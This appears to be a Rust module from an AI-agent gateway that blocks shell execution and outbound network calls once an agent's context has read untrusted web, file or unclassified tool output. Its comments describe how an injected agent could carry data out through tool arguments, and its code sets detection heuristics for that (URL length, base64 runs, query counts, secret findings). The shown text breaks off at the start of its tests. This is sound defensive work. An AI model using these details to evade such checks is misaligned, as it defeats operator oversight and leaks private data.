//! Taint tracking / agent firewall (Ring 3.1).
//!
//! Defends against prompt injection at the level of *actions*, not words: once a
//! run's context has touched an untrusted source (web, an uploaded file, an
//! unknown tool), high-privilege actions (exec, writing to prod, sending data
//! out) are denied. We do not try to detect "bad text" — we gate what a tainted
//! agent is allowed to *do*. See docs/07-taint-model.md.
//!
//! Pure logic here; the gateway maps tools → labels/capabilities, accumulates a
//! run's taint monotonically, and enforces the policy on the model's tool calls.

use crate::dlp::{Action, DlpMode, Finding, People};
use serde::{Deserialize, Serialize};
use std::collections::{BTreeSet, HashMap};

/// The set of taint labels a run has accumulated (e.g. `web`, `file`, `secrets`).
pub type Labels = BTreeSet<String>;

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize, Default)]
#[serde(rename_all = "lowercase")]
pub enum FirewallMode {
    #[default]
    Off,
    /// Record would-blocks without blocking.
    Shadow,
    /// Block denied actions.
    Enforce,
}

/// A rule: if the context carries any `when_any` label and the action needs any
/// `deny` capability, the action is blocked.
///
/// `name` is not decoration. Before 2026-08-26 a block produced one prose
/// sentence, so an operator could read a single refusal and could not answer
/// "which rule costs us the most false positives" over a week of them: two
/// refusals by different rules were indistinguishable strings. The name is
/// what makes the record groupable, which is what makes shadow mode worth
/// running.
#[derive(Debug, Clone)]
pub struct TaintRule {
    pub name: String,
    pub when_any: Vec<String>,
    pub deny: Vec<String>,
}

/// A refusal, in the parts a consumer can count rather than only display.
///
/// [`reason`](TaintVerdict::reason) still renders the sentence the wire
/// contract has always carried (the `x-fuse-taint` header and the 403 body),
/// so nothing an existing client parses changes; the fields exist alongside
/// it, for the record.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct TaintVerdict {
    /// The rule that fired, by name.
    pub rule: String,
    /// Everything the run was carrying at that moment, sorted.
    pub labels: Vec<String>,
    /// Every capability the action wanted, sorted.
    pub requested: Vec<String>,
    /// The subset of `requested` this rule refuses, sorted.
    pub denied: Vec<String>,
}

impl TaintVerdict {
    /// The human sentence. Unchanged from before the struct existed, on
    /// purpose: it is on the wire in two places.
    pub fn reason(&self) -> String {
        format!(
            "tainted context [{}] denies capability [{}]",
            self.labels.join(", "),
            self.denied.join(", ")
        )
    }
}

/// One tool invocation as the wire carries it: the name, and the id the wire
/// gave that particular block.
///
/// The id is what makes a human's clearance per BLOCK rather than per label.
/// [`tool_names_in`] walks the whole `messages[]` array, so a run's labels are
/// re-derived from the whole conversation on every turn, and an agent loop
/// resends the whole conversation. Without a way to say WHICH blocks somebody
/// reviewed, a clearance is spent by the next turn of the same conversation
/// and the release valve releases nothing.
///
/// Both wire shapes carry one. Anthropic puts it at `tool_use.id`, OpenAI at
/// `tool_calls[].id`, and both reference it back from the result block
/// (`tool_result.tool_use_id`, a tool message's `tool_call_id`).
///
/// `None` where the wire carried none, and a block with no id is never read as
/// reviewed. That direction is the safe one and the other is a bypass: a
/// caller who could launder a block past a clearance by omitting a field would
/// have a one-key way around the valve.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ToolUse {
    /// The block's own id, absent where the wire carried none.
    pub id: Option<String>,
    /// The tool that was called.
    pub name: String,
}

/// Extract tool calls from a request (message history) or a response, across
/// Anthropic (`tool_use`) and OpenAI (`tool_calls`) shapes, with the id each
/// block carries.
pub fn tool_uses_in(v: &serde_json::Value) -> Vec<ToolUse> {
    let mut out = Vec::new();

    // Anthropic response: top-level content array with tool_use blocks.
    push_tool_use_from_content(v.get("content"), &mut out);

    // Anthropic request: messages[].content[] tool_use; OpenAI messages[].tool_calls.
    if let Some(msgs) = v.get("messages").and_then(|m| m.as_array()) {
        for m in msgs {
            push_tool_use_from_content(m.get("content"), &mut out);
            push_openai_message_calls(Some(m), &mut out);
        }
    }

    // OpenAI response: choices[].message, its tool_calls and a legacy
    // function_call.
    if let Some(choices) = v.get("choices").and_then(|c| c.as_array()) {
        for ch in choices {
            push_openai_message_calls(ch.get("message"), &mut out);
        }
    }

    out
}

/// The names alone, for every caller that judges a tool and not a block.
///
/// Kept as its own function rather than inlined at each call site: the request
/// path asks this question in four places and only one of them is about a
/// human's review, so collapsing them would make three callers carry an id
/// they have no use for.
pub fn tool_names_in(v: &serde_json::Value) -> Vec<String> {
    tool_uses_in(v).into_iter().map(|t| t.name).collect()
}

/// The block types a provider's answer uses for a tool the PROVIDER ran: its
/// built-in search or fetch (`server_tool_use`) and a remote MCP server it
/// reached itself (`mcp_tool_use`).
///
/// Not [`tool_uses_in`]'s blocks, and that is the whole distinction. A `tool_use`
/// is a request the client will carry out, so it is judged before the client gets
/// it; one of these already happened by the time the gateway reads it, on the
/// provider's infrastructure, and there is nothing left to refuse.
pub const PROVIDER_TOOL_BLOCKS: [&str; 2] = ["server_tool_use", "mcp_tool_use"];

/// The name a citation on the OpenAI wire is read as. That wire records a search the
/// provider ran as a citation on the answer's text and no tool block, so there is no
/// name of the provider's to read, and this is the one the source map already carries.
pub const OPENAI_SEARCH_TOOL: &str = "web_search";

/// Whether an entry of an OpenAI answer's `annotations` cites a page the provider read.
pub fn is_provider_citation(annotation: &serde_json::Value) -> bool {
    annotation.get("type").and_then(|t| t.as_str()) == Some("url_citation")
}

/// Whether a content block records a tool the provider ran.
pub fn is_provider_tool_block(block: &serde_json::Value) -> bool {
    block
        .get("type")
        .and_then(|t| t.as_str())
        .is_some_and(|t| PROVIDER_TOOL_BLOCKS.contains(&t))
}

/// The tools the provider ran for this ANSWER, by the name the provider gave them
/// (CLAUDE.md invariant 143).
///
/// Reads the top-level `content[]` of an Anthropic response and the
/// `choices[].message.annotations[]` of an OpenAI one, and nothing else. `messages[]`
/// is deliberately not read: a conversation is written by the caller, and a provider's
/// answer is the one place these arrive that the caller has not had in its hands, which
/// is what makes the label an observation rather than a claim.
///
/// However many pages an OpenAI answer cites, it is one search here: a citation says a
/// page was read and not how many searches found it, and the label is the same.
pub fn provider_tools_in(v: &serde_json::Value) -> Vec<String> {
    let mut out = Vec::new();
    if let Some(blocks) = v.get("content").and_then(|c| c.as_array()) {
        for b in blocks.iter().filter(|b| is_provider_tool_block(b)) {
            if let Some(name) = b.get("name").and_then(|n| n.as_str()) {
                out.push(name.to_string());
            }
        }
    }
    let cited = v
        .get("choices")
        .and_then(|c| c.as_array())
        .into_iter()
        .flatten()
        .filter_map(|c| c.get("message")?.get("annotations")?.as_array())
        .flatten()
        .any(is_provider_citation);
    if cited {
        out.push(OPENAI_SEARCH_TOOL.to_string());
    }
    out
}

/// Tool names a request DECLARES as available (the top-level `tools[]` array),
/// as opposed to tools already invoked ([`tool_names_in`] reads `tool_use` /
/// `tool_calls`). A request-path PEP (the Wardryx enforcement hook) must gate
/// on declared tools too: a `deny_tool` policy has to fire when a forbidden
/// tool is merely offered to the model, because the proxy decides *before* the
/// model can emit the `tool_use` that would otherwise reveal the call. Anthropic
/// names a tool at `tools[].name`; OpenAI at `tools[].function.name`.
pub fn declared_tool_names_in(v: &serde_json::Value) -> Vec<String> {
    declared_tool_elements(v)
        .into_iter()
        .map(|(name, _)| name.to_string())
        .collect()
}

/// Every declared tool's name with the element that declared it: Anthropic's
/// `tools[].name`, OpenAI's `tools[].function.name` and `tools[].custom.name`
/// (a `custom` tool, invariant 160), and the older top-level `functions[].name`.
fn declared_tool_elements(v: &serde_json::Value) -> Vec<(&str, &serde_json::Value)> {
    let mut out = Vec::new();
    if let Some(tools) = v.get("tools").and_then(|t| t.as_array()) {
        for t in tools {
            // Anthropic: tools[].name
            if let Some(name) = t.get("name").and_then(|n| n.as_str()) {
                out.push((name, t));
            }
            // OpenAI: tools[].function.name, tools[].custom.name
            for kind in ["function", "custom"] {
                if let Some(name) = t
                    .get(kind)
                    .and_then(|f| f.get("name"))
                    .and_then(|n| n.as_str())
                {
                    out.push((name, t));
                }
            }
        }
    }
    // OpenAI before `tools`: functions[].name
    if let Some(functions) = v.get("functions").and_then(|f| f.as_array()) {
        for f in functions {
            if let Some(name) = f.get("name").and_then(|n| n.as_str()) {
                out.push((name, f));
            }
        }
    }
    out
}

/// [`declared_tool_names_in`] plus, for each declared tool, the byte length of
/// that whole tool element as `serde_json::to_string` renders it: shadow tool
/// pruning (W2a) prices the schema of a tool the policy would deny, and this
/// is the one traversal both callers need instead of two copies drifting
/// apart. Same wire shapes, same names, same order as
/// [`declared_tool_names_in`], so a caller that already trusts that
/// traversal's shape can trust this one too.
pub fn declared_tool_defs_in(v: &serde_json::Value) -> Vec<(String, usize)> {
    declared_tool_elements(v)
        .into_iter()
        .map(|(name, t)| {
            let len = serde_json::to_string(t).map(|s| s.len()).unwrap_or(0);
            (name.to_string(), len)
        })
        .collect()
}

fn push_tool_use_from_content(content: Option<&serde_json::Value>, out: &mut Vec<ToolUse>) {
    if let Some(blocks) = content.and_then(|c| c.as_array()) {
        for b in blocks {
            if b.get("type").and_then(|t| t.as_str()) == Some("tool_use") {
                if let Some(name) = b.get("name").and_then(|n| n.as_str()) {
                    out.push(ToolUse {
                        id: b
                            .get("id")
                            .and_then(|i| i.as_str())
                            .filter(|i| !i.is_empty())
                            .map(str::to_string),
                        name: name.to_string(),
                    });
                }
            }
        }
    }
}

/// One tool call an OpenAI chat message records, in whichever shape the wire
/// used for it (invariant 160): a `tool_calls[]` entry of type `function`
/// (`function.name`, `function.arguments`) or `custom` (`custom.name`,
/// `custom.input`), or the older message-level `function_call`
/// (`function_call.name`, `function_call.arguments`).
///
/// The one reading of these shapes. The request's history, a buffered answer
/// and the streamed hold all read a call through it, so a shape read in one
/// place is read in all of them.
#[derive(Debug, Clone, Copy, PartialEq)]
pub struct OpenAiCall<'a> {
    /// The entry's own id, absent where the wire carried none (a legacy
    /// `function_call` never does).
    pub id: Option<&'a str>,
    /// The tool's name, or `""` when no shape this gateway knows names one.
    /// An entry is never skipped for having no name: a client may still run
    /// it, so it is judged under the empty name, which no map names.
    pub name: &'a str,
    /// The raw arguments, as the entry carried them.
    pub args: Option<&'a serde_json::Value>,
    /// The arguments are free text by design (a `custom` tool's `input`), so a
    /// string is read as a string and not as JSON text that failed to parse.
    pub free_text: bool,
}

impl OpenAiCall<'_> {
    /// The arguments, read as [`ToolArgs`].
    pub fn tool_args(&self) -> ToolArgs {
        match self.args {
            Some(serde_json::Value::String(raw)) if !self.free_text => ToolArgs::from_raw(raw),
            Some(other) => ToolArgs::from_value(other),
            None => ToolArgs::Parsed(serde_json::Value::Null),
        }
    }
}

/// One shape of one `tool_calls[]` entry: the shape it was read from, its
/// name, its raw arguments, and whether they are free text.
#[derive(Debug, Clone, Copy, PartialEq)]
pub struct OpenAiCallPart<'a> {
    /// [`SHAPE_FUNCTION`], [`SHAPE_CUSTOM`], or [`SHAPE_NONE`] for an entry
    /// carrying neither object.
    pub shape: u8,
    pub name: Option<&'a str>,
    pub args: Option<&'a serde_json::Value>,
    pub free_text: bool,
}

/// A `tool_calls[]` entry's `function` object.
pub const SHAPE_FUNCTION: u8 = 0;
/// A `tool_calls[]` entry's `custom` object.
pub const SHAPE_CUSTOM: u8 = 1;
/// A `tool_calls[]` entry carrying neither object.
pub const SHAPE_NONE: u8 = 2;

/// Every shape one `tool_calls[]` entry carries, each read on its own: its
/// `function` object (`name`, `arguments`) and its `custom` object (`name`,
/// free-text `input`). An entry carrying both is two statements a client may
/// read either way, whatever its `type` says, so both are judged; one never
/// stands in for the other. An entry carrying neither is one part with no
/// name, judged under the empty name. A streamed delta carries a fragment of
/// one in the same shapes.
pub fn openai_call_parts(tc: &serde_json::Value) -> Vec<OpenAiCallPart<'_>> {
    let mut out = Vec::new();
    if let Some(f) = tc.get("function").filter(|f| f.is_object()) {
        out.push(OpenAiCallPart {
            shape: SHAPE_FUNCTION,
            name: f.get("name").and_then(|n| n.as_str()),
            args: f.get("arguments"),
            free_text: false,
        });
    }
    if let Some(c) = tc.get("custom").filter(|c| c.is_object()) {
        out.push(OpenAiCallPart {
            shape: SHAPE_CUSTOM,
            name: c.get("name").and_then(|n| n.as_str()),
            args: c.get("input"),
            free_text: true,
        });
    }
    if out.is_empty() {
        out.push(OpenAiCallPart {
            shape: SHAPE_NONE,
            name: None,
            args: None,
            free_text: false,
        });
    }
    out
}

/// The name and the raw arguments of a legacy `function_call` object, the
/// shape a message (or a streamed delta) used before `tool_calls`.
pub fn openai_legacy_parts(
    fc: &serde_json::Value,
) -> (Option<&str>, Option<&serde_json::Value>, bool) {
    (
        fc.get("name").and_then(|n| n.as_str()),
        fc.get("arguments"),
        false,
    )
}

/// Every tool call one OpenAI chat message records: its `tool_calls[]`
/// entries, then a legacy `function_call`. See [`OpenAiCall`].
pub fn openai_message_calls(msg: &serde_json::Value) -> Vec<OpenAiCall<'_>> {
    let mut out = Vec::new();
    if let Some(arr) = msg.get("tool_calls").and_then(|c| c.as_array()) {
        for tc in arr {
            let id = tc
                .get("id")
                .and_then(|i| i.as_str())
                .filter(|i| !i.is_empty());
            for part in openai_call_parts(tc) {
                out.push(OpenAiCall {
                    id,
                    name: part.name.unwrap_or(""),
                    args: part.args,
                    free_text: part.free_text,
                });
            }
        }
    }
    if let Some(fc) = msg.get("function_call").filter(|f| f.is_object()) {
        let (name, args, free_text) = openai_legacy_parts(fc);
        out.push(OpenAiCall {
            id: None,
            name: name.unwrap_or(""),
            args,
            free_text,
        });
    }
    out
}

fn push_openai_message_calls(msg: Option<&serde_json::Value>, out: &mut Vec<ToolUse>) {
    let Some(msg) = msg else {
        return;
    };
    for call in openai_message_calls(msg) {
        out.push(ToolUse {
            id: call.id.map(str::to_string),
            name: call.name.to_string(),
        });
    }
}

/// Map tool names to the taint labels their output carries (unknown tools →
/// `unclassified`, which is treated as untrusted).
///
/// A source carries a LIST of labels, per docs/07 B.2, which has always
/// specified `labels: [...]`. The built-in map was one label per tool until
/// 2026-08-26, so a read that is both an upload and PII could only be
/// described as one of them, and whichever the operator picked, the other
/// rule could never fire.
///
/// A source mapped to an EMPTY list is not "no labels": it is a tool nobody
/// classified, and it lands in `unclassified` with the unknown ones. The other
/// reading would turn a half-finished config into a way to launder untrusted
/// output into a trusted context.
pub fn labels_for_tools(names: &[String], sources: &HashMap<String, Vec<String>>) -> Labels {
    let mut labels = Labels::new();
    for n in names {
        if is_unclassified(n, sources) {
            labels.insert("unclassified".to_string());
        } else if let Some(mapped) = sources.get(n) {
            labels.extend(mapped.iter().cloned());
        }
    }
    labels
}

/// Whether a tool's output lands in `unclassified`: the source map names it
/// with no labels, or does not name it at all.
///
/// One function, so the labels a call carries and the log line that names an
/// unclassified tool (invariant 96) cannot disagree about which tools those are.
pub fn is_unclassified(name: &str, sources: &HashMap<String, Vec<String>>) -> bool {
    !matches!(sources.get(name), Some(mapped) if !mapped.is_empty())
}

/// The capability an action exercises when the policy names its tool nowhere.
///
/// The same word as the source label, on purpose: it says the same thing about
/// the tool from the other side. A rule denies it like any other capability.
pub const UNCLASSIFIED_CAPABILITY: &str = "unclassified";

/// Map tool names to the capabilities they exercise.
///
/// A tool the capability map names exercises that capability. A tool named in
/// NEITHER map exercises [`UNCLASSIFIED_CAPABILITY`]: nobody said what it does,
/// so it is not harmless (agent-security review 2026-10-17, F-003). Until then
/// such a tool requested nothing, so after a web read a model could call
/// `http_request`, `fetch` or any MCP tool outside the map with what it had
/// read in the arguments, and no rule had anything to deny. Sources already
/// failed closed ([`labels_for_tools`]); this is the same rule for actions.
///
/// A tool the source map names and the capability map does not is a read the
/// operator classified, and requests nothing, as before: a search after a
/// search is the commonest thing an agent does. That is a judgement, and its
/// cost is named: a classified read tool can still carry data out in its
/// arguments.
///
/// Whether a tool is unclassified is [`is_unclassified`], the one predicate the
/// source labels and the log line already share (invariant 96).
pub fn capabilities_for_tools(
    names: &[String],
    capabilities: &HashMap<String, String>,
    sources: &HashMap<String, Vec<String>>,
) -> BTreeSet<String> {
    names
        .iter()
        .filter_map(|n| match capabilities.get(n) {
            Some(cap) => Some(cap.clone()),
            None if is_unclassified(n, sources) => Some(UNCLASSIFIED_CAPABILITY.to_string()),
            None => None,
        })
        .collect()
}

/// Evaluate the rules; return the first block, if any.
///
/// First match wins, and the order is the config's order. Deliberately not
/// "collect every rule that would fire": a refusal is one decision, and a
/// record naming three rules would invite a reader to think three things went
/// wrong. The rules that did not get a turn are recoverable from the labels
/// and capabilities the verdict carries.
pub fn evaluate(
    labels: &Labels,
    requested: &BTreeSet<String>,
    rules: &[TaintRule],
) -> Option<TaintVerdict> {
    for rule in rules {
        let label_hit = rule.when_any.iter().any(|l| labels.contains(l));
        if !label_hit {
            continue;
        }
        // The read rule is never judged on its labels alone: whether a read after
        // private data is refused depends on what its arguments carry, which only
        // `read_argument_verdict` can see (design 4.2). Its other capabilities, if
        // an operator gives it any, are judged here as usual.
        let denied: Vec<String> = rule
            .deny
            .iter()
            .filter(|c| requested.contains(*c))
            .filter(|c| !(rule.name == READ_TOOL_RULE && c.as_str() == NETWORK_READ_CAPABILITY))
            .cloned()
            .collect();
        if !denied.is_empty() {
            return Some(TaintVerdict {
                rule: rule.name.clone(),
                labels: labels.iter().cloned().collect(),
                requested: requested.iter().cloned().collect(),
                denied,
            });
        }
    }
    None
}

/// The capability a read of another system's data exercises (agent-security
/// wave 1, T4, design 4.2). A read tool is a source (its output is labelled)
/// and a capability (its request goes out): the two maps are independent, so a
/// tool can be both.
pub const NETWORK_READ_CAPABILITY: &str = "network_read";

/// The rule that judges a read's arguments once the run holds private data.
///
/// [`evaluate`] never judges it on labels alone: whether a read after private
/// data is refused depends on what its arguments carry, which only
/// [`read_argument_verdict`] can see.
pub const READ_TOOL_RULE: &str = "read-tool-carries-data";

/// The labels that say a run holds data the operator did not publish.
pub const PRIVATE_DATA_LABELS: [&str; 3] = ["file", "email", "memory"];

/// The most bytes of URL path plus query a read may carry after private data.
pub const READ_URL_CAP_BYTES: usize = 512;

/// A run of base64 characters this long in an argument is data, not a word or a
/// path segment.
pub const READ_ENCODED_RUN_CHARS: usize = 64;

/// The most query parameters a read may carry after private data.
pub const READ_QUERY_PARAMS_CAP: usize = 8;

/// The most bytes of argument JSON a tool call is judged on (invariant 121):
/// 64 KiB, inclusive. A call whose arguments are longer is judged as carrying
/// [`ARGUMENTS_OVER_CAP`] rather than on a prefix, because a prefix of a JSON
/// document is not a document. The same bound holds on the buffered path, the
/// streamed hold and `/v1/fuse/check-tool-call`.
pub const TOOL_ARGUMENTS_CAP_BYTES: usize = 64 * 1024;

/// The finding for a call whose arguments are over [`TOOL_ARGUMENTS_CAP_BYTES`].
pub const ARGUMENTS_OVER_CAP: &str = "arguments_over_cap";

/// The finding for a call whose arguments are text that does not parse as JSON, or
/// JSON the scanner cannot read to its end. A client with a lenient parser may still
/// run what this gateway could not read.
pub const ARGUMENTS_UNREADABLE: &str = "arguments_unreadable";

/// The arguments of one tool call, as far as this gateway could read them.
#[derive(Debug, Clone, PartialEq)]
pub enum ToolArgs {
    /// Parsed JSON, within the cap. `Null` for a call with no arguments.
    Parsed(serde_json::Value),
    /// Non-empty text, within the cap, that does not parse as JSON.
    Unreadable(String),
    /// More than [`TOOL_ARGUMENTS_CAP_BYTES`]; never judged on a prefix.
    OverCap,
}

impl ToolArgs {
    /// Read the raw argument text one call carries (an OpenAI `arguments`
    /// string, or Anthropic `partial_json` fragments joined): empty is no
    /// arguments, longer than the cap is [`ToolArgs::OverCap`], text that does
    /// not parse, or can be read in two ways, is [`ToolArgs::Unreadable`].
    pub fn from_raw(raw: &str) -> Self {
        if raw.len() > TOOL_ARGUMENTS_CAP_BYTES {
            return ToolArgs::OverCap;
        }
        if raw.trim().is_empty() {
            return ToolArgs::Parsed(serde_json::Value::Null);
        }
        let read = crate::onereading::parse(raw.as_bytes()).ok();
        match read.and_then(|v| unwrap_encoded(v, 2)) {
            Some(v) => ToolArgs::Parsed(v),
            None => ToolArgs::Unreadable(raw.to_string()),
        }
    }

    /// Already-parsed arguments (an Anthropic `tool_use.input`, a JSON body's
    /// `arguments`): [`ToolArgs::OverCap`] when their compact JSON is longer
    /// than the cap, counted without serializing past it.
    pub fn from_value(v: &serde_json::Value) -> Self {
        if !fits_the_cap(v) {
            return ToolArgs::OverCap;
        }
        match v {
            // Arguments sent as their JSON text (an executor forwarding an
            // OpenAI `function.arguments` string) are read as that text is.
            // Free text may begin with a quotation mark and is then no JSON.
            serde_json::Value::String(raw)
                if looks_like_json(raw) && (!raw.trim_start().starts_with('"') || is_json(raw)) =>
            {
                ToolArgs::from_raw(raw)
            }
            _ => ToolArgs::Parsed(v.clone()),
        }
    }
}

/// Whether a string is JSON text of an object, an array or one more string.
fn looks_like_json(s: &str) -> bool {
    matches!(s.trim_start().as_bytes().first(), Some(b'{' | b'[' | b'"'))
}

/// Whether a string is one whole document of JSON, however deep it is.
fn is_json(s: &str) -> bool {
    serde_json::from_str::<serde::de::IgnoredAny>(s).is_ok()
}

/// Arguments encoded twice (a JSON string holding JSON text) are read as the
/// object they hold, up to `depth` times, so the URL caps see the URL rather
/// than one string that does not start with `http`. Text that is no JSON stays
/// the string it was, which is still scanned. `None` for JSON that this gateway
/// cannot read, or can read in two ways: an executor may read it.
fn unwrap_encoded(v: serde_json::Value, depth: u8) -> Option<serde_json::Value> {
    match v {
        serde_json::Value::String(ref s) if depth > 0 && looks_like_json(s) => {
            match crate::onereading::parse(s.as_bytes()) {
                Ok(inner) => unwrap_encoded(inner, depth - 1),
                Err(_) if is_json(s) => None,
                Err(_) => Some(v),
            }
        }
        other => Some(other),
    }
}

/// Whether a value's compact JSON fits [`TOOL_ARGUMENTS_CAP_BYTES`], counted by a
/// writer that stops at the cap, so a huge value is never serialized in full to
/// be measured. A value that cannot be serialized does not fit.
pub fn fits_the_cap(v: &serde_json::Value) -> bool {
    struct Counter(usize);
    impl std::io::Write for Counter {
        fn write(&mut self, buf: &[u8]) -> std::io::Result<usize> {
            self.0 += buf.len();
            if self.0 > TOOL_ARGUMENTS_CAP_BYTES {
                return Err(std::io::Error::other("over the cap"));
            }
            Ok(buf.len())
        }
        fn flush(&mut self) -> std::io::Result<()> {
            Ok(())
        }
    }
    let mut c = Counter(0);
    serde_json::to_writer(&mut c, v).is_ok()
}

/// One tool call a model's answer asks for: its name and its arguments, read
/// together so the two can never be paired wrongly.
#[derive(Debug, Clone, PartialEq)]
pub struct ToolCall {
    pub name: String,
    pub args: ToolArgs,
}

/// Every string value in a JSON document, at any depth. Object keys are not
/// values, so they are not read.
fn strings_in(v: &serde_json::Value, out: &mut Vec<String>) {
    match v {
        serde_json::Value::String(s) => out.push(s.clone()),
        serde_json::Value::Array(items) => items.iter().for_each(|i| strings_in(i, out)),
        serde_json::Value::Object(map) => map.values().for_each(|i| strings_in(i, out)),
        _ => {}
    }
}

/// The path and query of an http(s) URL string: everything from the `/` that
/// follows the host, or the empty string when there is none. `None` when the
/// text is not an http(s) URL at all.
fn path_and_query(text: &str) -> Option<&str> {
    let trimmed = text.trim_start();
    let head: String = trimmed
        .chars()
        .take(8)
        .collect::<String>()
        .to_ascii_lowercase();
    let scheme = if head.starts_with("https://") {
        8
    } else if head.starts_with("http://") {
        7
    } else {
        return None;
    };
    let after = &trimmed[scheme..];
    Some(match after.find('/') {
        Some(i) => &after[i..],
        None => "",
    })
}

/// Query parameters in a path and query: the `&`-separated, non-empty pieces
/// after the first `?`.
fn query_params(path_and_query: &str) -> usize {
    match path_and_query.split_once('?') {
        Some((_, query)) => query.split('&').filter(|p| !p.is_empty()).count(),
        None => 0,
    }
}

/// Whether the text holds a run of [`READ_ENCODED_RUN_CHARS`] or more characters
/// from the base64 alphabet (letters, digits, `+` and `/`). A hex string is a
/// run of that alphabet too. `=` is not in the run: it is padding, and a query
/// written `d=...` must not join its name to its value.
fn has_encoded_run(text: &str) -> bool {
    let mut run = 0usize;
    for c in text.chars() {
        if c.is_ascii_alphanumeric() || c == '+' || c == '/' {
            run += 1;
            if run >= READ_ENCODED_RUN_CHARS {
                return true;
            }
        } else {
            run = 0;
        }
    }
    false
}

/// What a read's arguments carry, by name: a secret kind from `dlp`, a PII kind
/// when `people` finds one that a call is stopped for, or one of `url_too_long`, `encoded_run` and
/// `too_many_params`. Empty when the arguments carry nothing. The names, never the text.
///
/// The arguments are one document, read as the scanner of a prompt reads one
/// (`dlp::scan_json`): member names, numbers and JSON inside a string included. The
/// caps on a text's shape hold for each of those readings (`dlp::each_reading`), and
/// for every string value as it stands. Arguments the scanner cannot read to their
/// end are [`ARGUMENTS_UNREADABLE`], never clean.
pub fn argument_findings<'a>(
    args: &serde_json::Value,
    people: impl Into<People<'a>>,
) -> Vec<String> {
    let mut found = BTreeSet::new();
    let mut shape = |text: &str| {
        if let Some(pq) = path_and_query(text) {
            if pq.len() > READ_URL_CAP_BYTES {
                found.insert("url_too_long".to_string());
            }
            if query_params(pq) > READ_QUERY_PARAMS_CAP {
                found.insert("too_many_params".to_string());
            }
        }
        if has_encoded_run(text) {
            found.insert("encoded_run".to_string());
        }
    };
    let mut whole = Vec::new();
    strings_in(args, &mut whole);
    whole.iter().for_each(|text| shape(text));
    let document = args.to_string();
    let read = crate::dlp::each_reading(&document, &mut shape)
        .and_then(|()| crate::dlp::scan_json(&document, true, people));
    match read {
        Ok(carried) => {
            // Nothing is masked in a call that is only judged, so what is to be masked stops it.
            let stops = |f: &Finding| f.action(DlpMode::Block) != Action::Record;
            let people = carried.pii.into_iter().filter(stops);
            let carried = carried.secrets.into_iter().chain(people);
            found.extend(carried.map(|f| f.kind.to_string()));
        }
        Err(_) => {
            found.insert(ARGUMENTS_UNREADABLE.to_string());
        }
    }
    found.into_iter().collect()
}

/// [`argument_findings`] for one call's arguments as read: an unreadable text is
/// scanned as text and also named [`ARGUMENTS_UNREADABLE`]; arguments over the
/// cap are named [`ARGUMENTS_OVER_CAP`] and nothing else, since a prefix is not
/// read.
pub fn call_argument_findings<'a>(args: &ToolArgs, people: impl Into<People<'a>>) -> Vec<String> {
    match args {
        ToolArgs::Parsed(v) => argument_findings(v, people),
        ToolArgs::Unreadable(raw) => {
            let mut found = argument_findings(&serde_json::Value::String(raw.clone()), people);
            found.push(ARGUMENTS_UNREADABLE.to_string());
            found.sort();
            found.dedup();
            found
        }
        ToolArgs::OverCap => vec![ARGUMENTS_OVER_CAP.to_string()],
    }
}

/// Judge a read's arguments after private data (design 4.2): refused when a
/// [`READ_TOOL_RULE`] whose labels the run carries denies the network read the
/// call requests, and the arguments carry anything [`argument_findings`] names.
///
/// `None` when the call is not a network read, when no such rule applies to the
/// run's labels, or when the arguments carry nothing. A read after web input
/// alone is not judged here: the label is not private data.
pub fn read_argument_verdict<'a>(
    labels: &Labels,
    requested: &BTreeSet<String>,
    args: &serde_json::Value,
    people: impl Into<People<'a>>,
    rules: &[TaintRule],
) -> Option<TaintVerdict> {
    read_call_verdict(
        labels,
        requested,
        &ToolArgs::Parsed(args.clone()),
        people,
        rules,
    )
}

/// [`read_argument_verdict`] for one call's arguments as read
/// ([`call_argument_findings`]). `requested` is what THIS call requests: a
/// read is judged on its own arguments, never on another call's in the same
/// answer.
pub fn read_call_verdict<'a>(
    labels: &Labels,
    requested: &BTreeSet<String>,
    args: &ToolArgs,
    people: impl Into<People<'a>>,
    rules: &[TaintRule],
) -> Option<TaintVerdict> {
    if !requested.contains(NETWORK_READ_CAPABILITY) {
        return None;
    }
    let rule = rules.iter().find(|r| {
        r.name == READ_TOOL_RULE
            && r.when_any.iter().any(|l| labels.contains(l))
            && r.deny.iter().any(|d| d == NETWORK_READ_CAPABILITY)
    })?;
    if call_argument_findings(args, people).is_empty() {
        return None;
    }
    Some(TaintVerdict {
        rule: rule.name.clone(),
        labels: labels.iter().cloned().collect(),
        requested: requested.iter().cloned().collect(),
        denied: vec![NETWORK_READ_CAPABILITY.to_string()],
    })
}

/// Every tool call a response asks for, name and arguments together, in the
/// order they appear: an Anthropic `tool_use` block (its `input` object), or an
/// OpenAI `choices[].message.tool_calls[]` entry (its `function.arguments`
/// string). A call with no name is skipped, as [`tool_names_in`] skips it, so
/// the names judged and the arguments judged are the same calls.
pub fn tool_calls_in(v: &serde_json::Value) -> Vec<ToolCall> {
    let mut out = Vec::new();
    if let Some(blocks) = v.get("content").and_then(|c| c.as_array()) {
        for b in blocks {
            if b.get("type").and_then(|t| t.as_str()) != Some("tool_use") {
                continue;
            }
            let Some(name) = b.get("name").and_then(|n| n.as_str()) else {
                continue;
            };
            let args = match b.get("input") {
                Some(input) => ToolArgs::from_value(input),
                None => ToolArgs::Parsed(serde_json::Value::Null),
            };
            out.push(ToolCall {
                name: name.to_string(),
                args,
            });
        }
    }
    if let Some(choices) = v.get("choices").and_then(|c| c.as_array()) {
        for ch in choices {
            let Some(message) = ch.get("message") else {
                continue;
            };
            for call in openai_message_calls(message) {
                out.push(ToolCall {
                    name: call.name.to_string(),
                    args: call.tool_args(),
                });
            }
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    fn sources() -> HashMap<String, Vec<String>> {
        HashMap::from([
            ("web_search".to_string(), vec!["web".to_string()]),
            ("read_upload".to_string(), vec!["file".to_string()]),
            ("vault_read".to_string(), vec!["secrets".to_string()]),
        ])
    }
    fn caps() -> HashMap<String, String> {
        HashMap::from([
            ("run_shell".to_string(), "exec".to_string()),
            ("send_email".to_string(), "network_egress".to_string()),
        ])
    }
    fn rules() -> Vec<TaintRule> {
        vec![
            TaintRule {
                name: "no-exec-after-untrusted".into(),
                when_any: vec!["web".into(), "file".into(), "unclassified".into()],
                deny: vec!["exec".into(), "network_egress".into()],
            },
            TaintRule {
                name: "anti-exfiltration".into(),
                when_any: vec!["secrets".into()],
                deny: vec!["network_egress".into()],
            },
        ]
    }

    #[test]
    fn extracts_tool_names_from_anthropic_response() {
        let resp = json!({"content":[{"type":"text","text":"hi"},{"type":"tool_use","name":"run_shell","input":{}}]});
